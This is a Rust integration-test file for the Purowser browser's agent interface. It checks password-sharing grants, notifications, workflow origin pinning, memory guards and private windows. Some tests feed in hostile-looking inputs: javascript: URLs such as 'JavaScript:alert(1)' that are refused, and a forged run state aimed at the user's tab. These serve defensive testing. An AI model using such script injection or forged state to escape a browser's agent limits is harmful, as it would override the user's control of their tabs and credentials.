    // Shared: nothing before the grant, not even the username.
    app.call(Command::Passwords {
        action: "share:on".into(),
    });
    assert_eq!(a.ok("credential.list", json!({}))["credentials"], json!([]));
    let (pp, uu, path) = (p.clone(), user.clone(), profile.clone());
    let asked = std::thread::spawn(move || {
        let mut c = Agent::connect(&path);
        c.ok("hello", json!({"protocol": "0.1", "token": "signer"}));
        c.call(
            "act.fill_credential",
            json!({"page": pp, "target": {"ref": uu}, "field": "username", "timeout_ms": 30_000}),
        )
    });
    app.until("sign-in request", |s| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .is_some_and(|t| t.contains("asks to sign in to 127.0.0.1"))
    });
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    asked.join().unwrap().expect("allowed");
    let filled = a.ok(
        "act.fill_credential",
        json!({"page": p, "target": {"ref": pass}, "field": "password"}),
    );
    a.ok("act.click", json!({"page": p, "target": {"ref": go}}));
    let text = a.ok("tree.read", json!({"page": p}))["text"].clone();
    assert!(
        text.as_str().unwrap().contains("Signed in as ann"),
        "{text}"
    );
    let seen = format!(
        "{filled}{}{}{}",
        a.ok("tree.view", json!({"page": p})),
        a.ok("journal.query", json!({"page": p})),
        a.ok("credential.list", json!({}))
    );
    assert!(!seen.contains(secret), "the password leaked: {seen}");
    assert_eq!(
        a.ok("credential.list", json!({}))["credentials"],
        json!([{"site": "127.0.0.1", "username": "ann", "granted": true, "vault": "user"}])
    );
    // An agent's tab is never offered for saving: its sign-in leaves no offer.
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(bar(&mut app), None);
    app.call(Command::Passwords {
        action: "share:off".into(),
    });
    assert_eq!(a.ok("credential.list", json!({}))["credentials"], json!([]));
    drop(a);

    // A headless host shares the user's store only with the flag (tests name the user's profile).
    let user_profile = profile.to_string_lossy().to_string();
    for (flag, shared) in [(false, false), (true, true)] {
        let mut args = vec!["--headless", login.as_str()];
        if flag {
            args.push("--share-passwords-with-agents");
        }
        let mut host = App::launch_env(&args, &[("PUROWSER_TEST_USER_PROFILE", &user_profile)]);
        host.wait(None, "finished", 0);
        let mut h = Agent::connect(host.profile());
        h.ok("hello", json!({"protocol": "0.1", "token": "signer"}));
        assert_eq!(h.ok("credential.list", json!({}))["credentials"], json!([]));
        let hp = h.ok("page.open", json!({"url": login}))["page"].clone();
        let tree = h.ok("tree.view", json!({"page": hp}));
        let hu = node(&tree, "textbox", "Username")["ref"].clone();
        let err = h
            .call(
                "act.fill_credential",
                json!({"page": hp, "target": {"ref": hu}, "field": "username"}),
            )
            .expect_err("no grant in the host");
        assert_eq!(
            err,
            if shared {
                "forbidden"
            } else {
                "invalid_request"
            }
        );
        drop(h);
        host.quit();
    }

    // The passwords window: a password shows only after authentication; Delete removes its record.
    let w = |app: &mut App, action: &str| {
        app.call(Command::Passwords {
            action: format!("window:{action}"),
        })
    };
    w(&mut app, "open");
    assert_eq!(
        w(&mut app, "state")["rows"],
        json!([{"site": "127.0.0.1", "username": "ann", "shown_chars": null}])
    );
    w(&mut app, "auth:no");
    w(&mut app, "show:0");
    assert!(w(&mut app, "state")["rows"][0]["shown_chars"].is_null());
    w(&mut app, "auth:yes");
    w(&mut app, "show:0");
    // Read off the main thread (the Keychain may ask first), then shown.
    let mut shown = Value::Null;
    for _ in 0..50 {
        shown = w(&mut app, "state")["rows"][0]["shown_chars"].clone();
        if !shown.is_null() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(shown, json!(secret.len()));
    // Copy, and a click on the shown password, copy it (to the tests' stand-in, never the user's clipboard) and say
    // Copied for a moment.
    let copied = |app: &mut App| w(app, "state")["copied_chars"].clone();
    w(&mut app, "copy:0");
    let mut said = Value::Null;
    for _ in 0..50 {
        said = w(&mut app, "state")["copy_titles"][0].clone();
        if said == "Copied" {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(said, "Copied");
    assert_eq!(copied(&mut app), json!(secret.len()));
    std::thread::sleep(Duration::from_millis(1700));
    assert_eq!(
        w(&mut app, "state")["copy_titles"][0],
        "Copy",
        "only for a moment"
    );
    assert_eq!(
        w(&mut app, "state")["rows"][0]["shown_chars"],
        json!(secret.len())
    );
    w(&mut app, "click:0");
    assert_eq!(
        w(&mut app, "state")["rows"][0]["shown_chars"],
        json!("Copied".len()),
        "the shown password says Copied"
    );
    assert_eq!(copied(&mut app), json!(secret.len()));
    w(&mut app, "delete:0");
    assert_eq!(w(&mut app, "state")["rows"], json!([]));
    assert_eq!(
        app.call(Command::Passwords {
            action: "list".into()
        }),
        json!([])
    );
    let mut index = String::new();
    for _ in 0..50 {
        index = std::fs::read_to_string(profile.join("passwords.json")).unwrap_or_default();
        if !index.contains("sealed") {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert!(
        !index.contains("sealed"),
        "the record is gone from the file"
    );
    w(&mut app, "close");
    app.quit();
}

/// IT-331: web notifications in the user's tabs, delivered to the test stand-in (never Notification
/// Center).
/// - A site asks in the tab's permission dialog; allowed, it is kept for the site.
/// - Its notification is delivered with the site, and the page hears it was shown. A click brings its tab forward
///   and the page hears the click.
/// - An agent's tab notifies no one.
/// - Reset in the site panel, the page is back to asking; declined, it is kept as blocked.
#[test]
#[ignore]
fn it331_web_notifications() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/notify")]);
    app.wait(None, "finished", 0);
    let title = |s: &Value, i: usize| {
        s["windows"][0]["tabs"][i]["title"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    app.until("loaded", |s| title(s, 0) == "perm0:default");
    let page = tab_id(&app.active_tab());
    let stored = |app: &App| {
        std::fs::read_to_string(app.profile().join("site-permissions.json")).unwrap_or_default()
    };
    let delivered = |app: &mut App| {
        app.call(Command::Notifications {
            action: "delivered".into(),
        })
    };

    // Asked in the tab, allowed, kept.
    app.call(Command::ClickPage {
        selector: "#ask".into(),
        modifiers: None,
    });
    app.until("permission asked", |s| {
        s["windows"][0]["tabs"][0]["pending"] == 1
    });
    let asked = app.call(Command::Log).to_string();
    assert!(asked.contains("wants to show notifications."), "{asked}");
    app.call(Command::Click {
        control: "dialog_ok".into(),
    });
    app.until("allowed", |s| title(s, 0) == "perm:granted");
    assert!(
        stored(&app).contains("\"notifications\": true"),
        "{}",
        stored(&app)
    );

    // Delivered with the site; the page hears it shown.
    app.call(Command::ClickPage {
        selector: "#show".into(),
        modifiers: None,
    });
    app.until("shown", |s| title(s, 0) == "shown:1");
    let d = delivered(&mut app);
    assert_eq!(d.as_array().map(Vec::len), Some(1), "{d}");
    assert_eq!(d[0]["title"], "Hello 1");
    assert_eq!(d[0]["site"], "127.0.0.1");
    assert_eq!(d[0]["body"], "From the fixture");
    assert_eq!(d[0]["tab"], json!(page));
    // The same tag replaces it.
    app.call(Command::ClickPage {
        selector: "#show".into(),
        modifiers: None,
    });
    app.until("shown again", |s| title(s, 0) == "shown:2");
    let d = delivered(&mut app);
    assert_eq!(d.as_array().map(Vec::len), Some(1), "{d}");
    assert_eq!(d[0]["title"], "Hello 2");

    // A click from another tab: the tab comes forward, the page hears it.
    app.call(Command::Click {
        control: "new_tab".into(),
    });
    app.until("another tab in front", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .is_some_and(|t| t.len() == 2)
    });
    assert_ne!(tab_id(&app.active_tab()), page);
    assert_eq!(
        app.call(Command::Notifications {
            action: "click:0".into()
        }),
        json!(true)
    );
    app.until("clicked", |s| title(s, 0) == "clicked:2");
    assert_eq!(tab_id(&app.active_tab()), page, "the tab came forward");
    assert_eq!(delivered(&mut app), json!([]));

    // An agent's tab notifies no one.
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "notifier"}));
    let p = a.ok("page.open", json!({"url": fx.url("/notify")}))["page"].clone();
    for button in ["Ask", "Show"] {
        let tree = a.ok("tree.view", json!({"page": p}));
        let r = node(&tree, "button", button)["ref"].clone();
        a.ok("act.click", json!({"page": p, "target": {"ref": r}}));
    }
    std::thread::sleep(Duration::from_millis(500));
    assert_eq!(delivered(&mut app), json!([]), "an agent's tab notified");
    drop(a);

    // Reset: the page is back to asking. Declined: kept as blocked.
    app.call(Command::SelectTab { tab: page });
    app.call(Command::SitePanel {
        press: Some("Reset Permissions".into()),
    });
    assert!(!stored(&app).contains("notifications"));
    app.until_eval(
        None,
        "Notification.permission === 'default'",
        "back to asking",
    );
    app.call(Command::ClickPage {
        selector: "#ask".into(),
        modifiers: None,
    });
    app.until("asked again", |s| {
        s["windows"][0]["tabs"][0]["pending"] == 1
    });
    app.call(Command::Click {
        control: "dialog_cancel".into(),
    });
    app.until("declined", |s| title(s, 0) == "perm:denied");
    assert!(
        stored(&app).contains("\"notifications\": false"),
        "{}",
        stored(&app)
    );
    app.quit();
}

/// IT-332: a workflow run doesn't turn the access it started with into lasting access (plan).
/// - Its tab is pinned to where the workflow opened or navigated it, after the redirects. A click that leaves for
///   another origin ends the run (`diverged`) before the next step reads or acts there.
/// - A navigate step moves the pin. A sign-in popup leaves the workflow's tab its tab.
/// - The pin is kept in the run's state: a page moved while the run was paused stops it on resume.
/// - The user taking the tab over, or closing it, mid-run stops the run before it acts.
/// - A run never acts on a user's tab: a state naming one gets nothing done there.
#[test]
#[ignore]
fn it332_workflow_access_over_a_run() {
    use serde_json::json;
    let fx = Fixtures::start();
    let start = fx.url("/wf/leave");
    let local = |path: &str| fx.url(path).replace("127.0.0.1", "localhost");
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let user_tab = tab_id(&app.active_tab());
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "runner"}));
    let save = |a: &mut Agent, name: &str, steps: Value| {
        a.ok(
            "workflow.save",
            json!({"name": name, "description": name, "scope": {"origin": "127.0.0.1"}, "steps": steps}),
        );
    };
    let run = |a: &mut Agent, name: &str| a.ok("workflow.run", json!({"name": name}));
    let origin_127 = fx.url("/").trim_end_matches('/').to_string();
    let origin_local = local("/").trim_end_matches('/').to_string();

    // A redirect chain at open: pinned at its end (another origin), and the run goes on there.
    let hop = format!("{}?to={}", fx.url("/wf/hop"), local("/wf/arrived"));
    save(
        &mut a,
        "hop",
        json!([
            {"kind": "open", "url": hop},
            {"kind": "find", "into": "next", "role": "button", "name": "Next"},
            {"kind": "act", "action": "click", "target": "next"},
            {"kind": "result", "value": "ok"}
        ]),
    );
    let r = run(&mut a, "hop");
    assert_eq!(r["status"], "done", "{r}");

    // A click that leaves for another origin: the next step doesn't read there.
    let leave = format!("{start}?to={}", local("/wf/arrived"));
    save(
        &mut a,
        "leave",
        json!([
            {"kind": "open", "url": leave},
            {"kind": "find", "into": "link", "role": "link", "name": "Leave"},
            {"kind": "act", "action": "click", "target": "link"},
            {"kind": "wait", "text": "Arrived", "timeout_ms": 10000},
            {"kind": "find", "into": "next", "role": "button", "name": "Next"},
            {"kind": "act", "action": "click", "target": "next", "side_effect": true},
            {"kind": "result", "value": "should not get here"}
        ]),
    );
    let r = run(&mut a, "leave");
    assert_eq!(r["status"], "diverged", "{r}");
    let reason = r["reason"].as_str().unwrap_or_default();
    assert!(
        reason.contains(&format!("moved from {origin_127} to {origin_local}")),
        "{r}"
    );
    assert!(r.get("side_effects_done").is_none(), "{r}");

    // A navigate step moves the pin; a sign-in popup leaves the workflow's tab its tab.
    save(
        &mut a,
        "navigate",
        json!([
            {"kind": "open", "url": leave},
            {"kind": "find", "into": "signin", "role": "button", "name": "Sign in"},
            {"kind": "act", "action": "click", "target": "signin"},
            {"kind": "find", "into": "next", "role": "button", "name": "Next"},
            {"kind": "navigate", "url": local("/wf/arrived")},
            {"kind": "find", "into": "next", "role": "button", "name": "Next"},
            {"kind": "act", "action": "click", "target": "next"},
            {"kind": "result", "value": "ok"}
        ]),
    );
    let r = run(&mut a, "navigate");
    assert_eq!(r["status"], "done", "{r}");

    // Paused (an input step): the state keeps the pin.
    let paused = |a: &mut Agent, name: &str| {
        save(
            a,
            name,
            json!([
                {"kind": "open", "url": leave},
                {"kind": "input", "into": "ok", "question": "Go on?"},
                {"kind": "find", "into": "next", "role": "button", "name": "Next"},
                {"kind": "act", "action": "click", "target": "next", "side_effect": true},
                {"kind": "result", "value": "clicked"}
            ]),
        );
        let r = run(a, name);
        assert_eq!(r["status"], "needs_input", "{r}");
        assert_eq!(r["state"]["origin"], json!(origin_127), "{r}");
        r["state"].clone()
    };
    let resume = |a: &mut Agent, name: &str, state: &Value| {
        a.ok(
            "workflow.run",
            json!({"name": name, "resume": state, "answer": "yes", "allow_side_effects": true}),
        )
    };
    // Moved while paused: stopped on resume.
    let state = paused(&mut a, "moved");
    a.ok(
        "page.navigate",
        json!({"page": state["page"], "url": local("/wf/arrived")}),
    );
    let r = resume(&mut a, "moved", &state);
    assert_eq!(r["status"], "diverged", "{r}");
    assert!(
        r["reason"]
            .as_str()
            .unwrap_or_default()
            .contains("moved from"),
        "{r}"
    );

    // The user takes the tab over while it is paused: the side effect doesn't happen.
    let state = paused(&mut a, "taken");
    let tab: u64 = state["page"]
        .as_str()
        .and_then(|p| p.rsplit('.').next())
        .and_then(|t| t.parse().ok())
        .expect("a page id");
    app.call(Command::SelectTab { tab });
    app.until("watched", |s| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .is_some_and(|b| b.contains("runner is working"))
    });
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    app.until("taken over", |s| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .is_some_and(|b| b.contains("You have control"))
    });
    let r = resume(&mut a, "taken", &state);
    assert_eq!(r["status"], "diverged", "{r}");
    assert!(r.get("side_effects_done").is_none(), "{r}");

    // Closed while paused: stopped.
    let state = paused(&mut a, "closed");
    a.ok("page.close", json!({"page": state["page"]}));
    let r = resume(&mut a, "closed", &state);
    assert_eq!(r["status"], "diverged", "{r}");

    // A state naming the user's tab gets nothing done there.
    let mut forged = paused(&mut a, "forged");
    let window = forged["page"]
        .as_str()
        .and_then(|p| p.strip_prefix('p')?.split('.').next())
        .unwrap_or("1")
        .to_string();
    forged["page"] = json!(format!("p{window}.{user_tab}"));
    let r = resume(&mut a, "forged", &forged);
    assert_eq!(r["status"], "diverged", "{r}");
    assert!(r.get("side_effects_done").is_none(), "{r}");
    drop(a);
    app.quit();
}

/// IT-333: a page that changes its own icon after it loaded (an unread badge) shows it on its tab: a `data:`
/// icon and a fetched one. The page's icon is its last icon link. Another document goes back to the site's icon,
/// which a document's first change soon after it came becomes (a dark-mode swap); an agent's tab never shows one.
#[test]
#[ignore]
fn it333_page_icon_changes() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Icons")]);
    app.wait(None, "finished", 0);
    let icon = |s: &Value| s["windows"][0]["tabs"][0]["icon"].clone();
    // A 1×1 PNG as a data: address.
    let dot = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg==";
    app.eval(&format!(
        "const l = document.createElement('link'); l.rel = 'icon'; l.href = '{dot}'; document.head.appendChild(l); 1"
    ));
    app.until("the page's own icon", |s| icon(s) == "own");
    // Changed again, to a fetched one.
    app.eval(&format!(
        "document.querySelector('link[rel=icon]').href = '{}'; 1",
        fx.url("/swatch.png")
    ));
    std::thread::sleep(Duration::from_millis(300));
    app.until("still its own", |s| icon(s) == "own");
    // A page that keeps a fixed icon link first and changes another after it for the state of the moment (as X
    // does for unread messages): the last link declared is the page's icon, when it changes and when it changes back.
    let from = |s: &Value| s["windows"][0]["tabs"][0]["icon_href"].clone();
    let (plain, dotted) = (fx.url("/swatch.png"), fx.url("/swatch.png?unread"));
    app.eval(&format!(
        "document.head.insertAdjacentHTML('afterbegin', \"<link rel='icon' href='{dot}'>\"); 1"
    ));
    app.eval(&format!(
        "[...document.querySelectorAll('link[rel=icon]')].pop().href = '{dotted}'; 1"
    ));
    app.until("the last link's icon", |s| from(s) == dotted.as_str());
    app.eval(&format!(
        "[...document.querySelectorAll('link[rel=icon]')].pop().href = '{plain}'; 1"
    ));
    app.until("and back, without a navigation", |s| {
        from(s) == plain.as_str()
    });
    // Another document: the page's own icons went with it, and none of them became the site's. They were the
    // moment's (an unread badge came as the page started, as X's does, and stayed as the site's icon after it was
    // read, on every page and after a reload).
    let since = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/page?title=Next"),
    });
    app.wait(None, "finished", since);
    std::thread::sleep(Duration::from_millis(1200));
    let now = icon(&app.state());
    assert!(
        now != "own" && now != "site",
        "a badge isn't the site's icon: {now}"
    );

    // An icon swapped in for dark mode as the page starts (its address says so) is the site's icon from then on,
    // kept for the next launch: seen on the next document too.
    app.eval(&format!(
        "const l = document.createElement('link'); l.rel = 'icon'; l.href = '{}'; document.head.appendChild(l); 1",
        fx.url("/swatch.png?favicon-dark")
    ));
    app.until("the page's own icon", |s| icon(s) == "own");
    let since = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/page?title=After"),
    });
    app.wait(None, "finished", since);
    app.until("the site's icon, from the dark-mode swap", |s| {
        icon(s) == "site"
    });

    // An agent's tab: no icon, whatever its page sets.
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "iconless"}));
    a.ok("page.open", json!({"url": fx.url("/page?title=Agent")}));
    let agent_tab = |app: &mut App| {
        app.state()["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .find(|t| t["owner"] == "agent:iconless")
            .expect("the agent's tab")
            .clone()
    };
    let id = agent_tab(&mut app)["id"].as_u64().unwrap();
    app.call(Command::Eval {
        tab: Some(id),
        js: format!(
            "const l = document.createElement('link'); l.rel = 'icon'; l.href = '{dot}'; document.head.appendChild(l); 1"
        ),
    });
    std::thread::sleep(Duration::from_millis(500));
    let t = agent_tab(&mut app);
    assert!(t["icon"].is_null(), "{t}");
    app.quit();
}

/// IT-334: the tab the user is looking at, nearing the memory guard's limit and still growing, is warned about once
/// before it is stopped: the bar names it, its size and the limit. Here the limit is 600 MB (960 MB for the tab
/// in use), so the warning comes past 672 MB and the stop past 960 MB.
#[test]
#[ignore]
fn it334_memory_warning_before_the_stop() {
    let fx = Fixtures::start();
    let mut app = App::launch_env(&[&fx.url("/memgrow")], &[("PUROWSER_GUARD_MB", "600")]);
    app.wait(None, "finished", 0);
    let bar = app.until("the warning", |s| {
        s["windows"][0]["memory_bar"]
            .as_str()
            .is_some_and(|t| t.contains("is using"))
    });
    let text = bar["windows"][0]["memory_bar"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(
        text.starts_with("“MemGrow” is using ") && text.contains("Purowser stops a tab at 960 MB"),
        "{text}"
    );
    // Said before the stop: the page still runs.
    assert_eq!(bar["windows"][0]["tabs"][0]["overlay"], "none", "{bar}");
    app.quit();
}

/// IT-376: a page of the user's that doesn't answer while it grows fast is stopped long before the memory limit, and
/// the tab offers a reload. (A page that grows as fast but answers is left alone: IT-334.) Here it grows by about
/// 100 MB a second against a 3 GB limit, so the limit alone would take some 30 s.
#[test]
#[ignore]
fn it376_runaway_stopped_early() {
    let fx = Fixtures::start();
    let mut app = App::launch_env(&[&fx.url("/memhang")], &[("PUROWSER_GUARD_MB", "3000")]);
    let started = Instant::now();
    let stopped = app.until("stopped for memory", |s| {
        s["windows"][0]["tabs"][0]["overlay"] == "memory_limit"
    });
    let took = started.elapsed();
    assert!(
        took < Duration::from_secs(20),
        "stopped early, not at the limit: {took:?}"
    );
    let _ = stopped;
    app.quit();
}

/// IT-377: the workflows window. Every agent's saved workflows are listed; the user chooses one, fills its
/// parameters and runs it: it runs as its agent, in that agent's tab, which is closed once the result shows. A run
/// that asks is asked in the window, and goes on with the user's answer.
#[test]
#[ignore]
fn it377_workflows_window() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "maker"}));
    let page = fx.url("/page?title={word}");
    a.ok(
        "workflow.save",
        json!({"name": "shout", "description": "Says a word loudly.", "scope": {"origin": "127.0.0.1"},
            "params": ["word"], "steps": [
                {"kind": "open", "url": page},
                {"kind": "transform", "inputs": {"w": "{word}"}, "code": "return inputs.w.toUpperCase() + '!';", "into": "loud"},
                {"kind": "result", "value": "{loud}"}]}),
    );
    a.ok(
        "workflow.save",
        json!({"name": "ask-color", "scope": {"origin": "127.0.0.1"}, "steps": [
            {"kind": "open", "url": fx.url("/page?title=Colors")},
            {"kind": "input", "into": "color", "question": "Which color?"},
            {"kind": "result", "value": "{color}"}]}),
    );
    let ww = |app: &mut App, action: &str| {
        app.call(Command::WorkflowsWindow {
            action: action.into(),
        })
    };
    let agent_tabs = |s: &Value| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|t| t["owner"] == "agent:maker")
            .count()
    };
    ww(&mut app, "open");
    let state = ww(&mut app, "state");
    assert_eq!(
        state["rows"],
        json!([
            {"name": "ask-color", "agent": "maker", "site": "127.0.0.1"},
            {"name": "shout", "agent": "maker", "site": "127.0.0.1"}
        ]),
        "{state}"
    );
    ww(&mut app, "choose:1");
    assert_eq!(ww(&mut app, "state")["fields"], json!(["word"]));
    ww(&mut app, "set:word=hello");
    ww(&mut app, "run");
    let mut done = Value::Null;
    for _ in 0..200 {
        done = ww(&mut app, "state");
        if done["run"]["status"] != "running" {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(
        done["run"],
        json!({"status": "done", "result": "HELLO!"}),
        "{done}"
    );
    app.until("its tab closed", |s| agent_tabs(s) == 0);

    // One that asks: asked here, and on with the answer.
    ww(&mut app, "choose:0");
    ww(&mut app, "run");
    let mut asked = Value::Null;
    for _ in 0..200 {
        asked = ww(&mut app, "state");
        if asked["run"]["status"] != "running" {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(asked["run"]["status"], "asking", "{asked}");
    assert_eq!(asked["run"]["question"], "Which color?", "{asked}");
    ww(&mut app, "answer:teal");
    let mut answered = Value::Null;
    for _ in 0..200 {
        answered = ww(&mut app, "state");
        if answered["run"]["status"] != "running" {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(
        answered["run"],
        json!({"status": "done", "result": "teal"}),
        "{answered}"
    );

    // A step that changes something outside the page waits for Allow; Cancel stops the run there.
    a.ok(
        "workflow.save",
        json!({"name": "verify", "scope": {"origin": "127.0.0.1"}, "steps": [
            {"kind": "open", "url": fx.url("/challenge/code")},
            {"kind": "find", "into": "b", "role": "button", "name": "Continue", "exact": true},
            {"kind": "act", "action": "click", "target": "b", "side_effect": true},
            {"kind": "result", "value": "clicked"}]}),
    );
    ww(&mut app, "search:verify");
    ww(&mut app, "choose:0");
    let until_settled = |app: &mut App| -> Value {
        let mut s = Value::Null;
        for _ in 0..200 {
            s = app.call(Command::WorkflowsWindow {
                action: "state".into(),
            });
            if s["run"]["status"] != "running" {
                break;
            }
            std::thread::sleep(Duration::from_millis(50));
        }
        s
    };
    ww(&mut app, "run");
    let held = until_settled(&mut app);
    assert_eq!(held["run"]["side_effect"], true, "{held}");
    assert!(
        held["run"]["question"]
            .as_str()
            .unwrap_or_default()
            .contains("changes something outside the page"),
        "{held}"
    );
    ww(&mut app, "cancel");
    assert_eq!(ww(&mut app, "state")["run"]["status"], "stopped");
    ww(&mut app, "run");
    until_settled(&mut app);
    ww(&mut app, "allow");
    let allowed = until_settled(&mut app);
    assert_eq!(
        allowed["run"],
        json!({"status": "done", "result": "clicked"}),
        "{allowed}"
    );
    app.quit();
}

/// IT-378: the address field follows the shown tab's page when it changes on its own (an agent navigating its tab
/// the user watches, a site changing its address), also while the field has the focus with nothing typed in it.
/// (Focused, it kept the old address: an agent's navigations didn't show.)
#[test]
#[ignore]
fn it378_address_follows_the_page() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "nav"}));
    let p = a.ok("page.open", json!({"url": fx.url("/page?title=One")}))["page"].clone();
    let tab = app.state()["windows"][0]["tabs"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["owner"] == "agent:nav")
        .unwrap()["id"]
        .as_u64()
        .unwrap();
    app.call(Command::SelectTab { tab });
    let address = |app: &mut App| {
        app.state()["windows"][0]["address"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    app.until("the agent's page shown", |s| {
        s["windows"][0]["address"]
            .as_str()
            .is_some_and(|a| a.ends_with("title=One"))
    });
    // The field focused, nothing typed.
    let st = app.state();
    let num = |v: &Value, i: usize| v.as_array().unwrap()[i].as_f64().unwrap();
    let field = st["windows"][0]["layout"]["address"].clone();
    let content = st["windows"][0]["layout"]["content"].clone();
    let click = |app: &mut App, x: f64, y: f64| {
        app.call(Command::WindowClick {
            x,
            y,
            clicks: None,
            drag_to_y: None,
            window: None,
            drag_to: None,
            hold_ms: Some(90),
        });
    };
    click(
        &mut app,
        num(&content, 0) + num(&content, 2) / 2.0,
        num(&content, 1) + num(&content, 3) - 40.0,
    );
    std::thread::sleep(Duration::from_millis(300));
    click(
        &mut app,
        num(&field, 0) + num(&field, 2) - 40.0,
        num(&field, 1) + num(&field, 3) / 2.0,
    );
    app.until("the field focused", |s| {
        s["windows"][0]["address_editing"] == true
    });
    a.ok(
        "page.navigate",
        json!({"page": p, "url": fx.url("/page?title=Two")}),
    );
    app.until("the new address, the field still focused", |s| {
        s["windows"][0]["address"]
            .as_str()
            .is_some_and(|a| a.ends_with("title=Two"))
    });
    // A site changing its own address (a single-page site).
    app.call(Command::Eval {
        tab: Some(tab),
        js: "history.pushState({}, '', '/page?title=Three'); 1".into(),
    });
    app.until("the site's new address", |s| {
        s["windows"][0]["address"]
            .as_str()
            .is_some_and(|a| a.ends_with("title=Three"))
    });
    let _ = address(&mut app);
    // A javascript: address from an agent is refused (it became a web search for its text).
    assert_eq!(
        a.call(
            "page.navigate",
            json!({"page": p, "url": "javascript:void(document.title='x')"})
        ),
        Err("invalid_request".into())
    );
    assert!(
        a.last_error["message"]
            .as_str()
            .unwrap_or_default()
            .contains("run_script"),
        "{}",
        a.last_error
    );
    assert_eq!(
        a.call("page.open", json!({"url": "JavaScript:alert(1)"})),
        Err("invalid_request".into())
    );
    app.quit();
}

/// IT-379: a private window (D-43) leaves nothing behind. A unique word in a private page's address, title, cookie
/// and storage is nowhere in the profile or Purowser's WebKit folders after quitting, while the same steps in a
/// normal window leave it in the history (so the search can find it). Private cookies stay out of normal windows and
/// are gone once the last private window closes. Agents don't see private tabs and their pages don't go there; the
/// assistant doesn't open there; the window says it is private.
#[test]
#[ignore]
fn it379_private_window_leaves_nothing() {
    use serde_json::json;
    let stamp = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_millis();
    let (secret, normal) = (format!("PwCanaryP{stamp}"), format!("PwCanaryN{stamp}"));
    let started = std::time::SystemTime::now();
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url(&format!("/page?title={normal}"))]);
    app.wait(None, "finished", 0);
    let profile = app.profile().to_path_buf();
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "spy"}));
    // A light theme with a tint: the private window keeps its own look, and its pages the user's theme.
    app.call(Command::Theme {
        appearance: Some("light".into()),
        accent: None,
        tint: Some("pink".into()),
    });
    app.call(Command::Eval {
        tab: None,
        js: format!("document.cookie = 'n={normal}; max-age=99999'; localStorage.setItem('n', '{normal}'); 1"),
    });

    app.call(Command::MenuAction {
        selector: "newPrivateWindow:".into(),
    });
    app.until("a private window", |s| {
        s["windows"].as_array().is_some_and(|w| w.len() == 2) && s["windows"][1]["private"] == true
    });
    let pw = |app: &mut App, action: String| app.call(Command::PrivateWindow { action });
    pw(
        &mut app,
        format!("navigate:{}", fx.url(&format!("/page?title={secret}"))),
    );
    app.until("the private page", |s| {
        s["windows"][1]["tabs"][0]["title"].as_str() == Some(secret.as_str())
    });
    let st = app.state();
    assert_eq!(st["windows"][0]["private"], false, "{st}");
    // No notes, bookmarks or assistant there; its mark instead.
    assert_eq!(
        st["windows"][1]["chrome"],
        json!({"star": false, "notes": false, "assistant": false, "bookmarks_bar": false, "private_badge": true}),
        "{st}"
    );
    assert_eq!(st["windows"][0]["chrome"]["star"], true, "{st}");
    assert_eq!(st["windows"][0]["chrome"]["private_badge"], false, "{st}");
    // Saved passwords don't fill there by default.
    assert_eq!(pw(&mut app, "passwords".into()), json!(false));
    // Its page follows the user's (light) theme, not the window's dark chrome.
    let scheme = "eval:String(matchMedia('(prefers-color-scheme: dark)').matches)";
    assert_eq!(pw(&mut app, scheme.into()), json!("false"));
    if let Some(dir) = std::env::var_os("PW_SHOTS") {
        let dir = std::path::PathBuf::from(dir);
        pw(
            &mut app,
            format!("screenshot:{}", dir.join("private-page.png").display()),
        );
        app.call(Command::Screenshot {
            path: dir.join("normal.png").display().to_string(),
        });
    }
    assert!(
        st["windows"][1]["title"]
            .as_str()
            .unwrap_or_default()
            .contains("(Private)"),
        "{st}"
    );
    let set = pw(
        &mut app,
        format!(
            "eval:document.cookie = 's={secret}; max-age=99999'; localStorage.setItem('s', '{secret}'); document.cookie"
        ),
    );
    assert!(set.as_str().unwrap_or_default().contains(&secret), "{set}");
    // Not from the profile's store, nor into it.
    assert!(!set.as_str().unwrap_or_default().contains(&normal), "{set}");
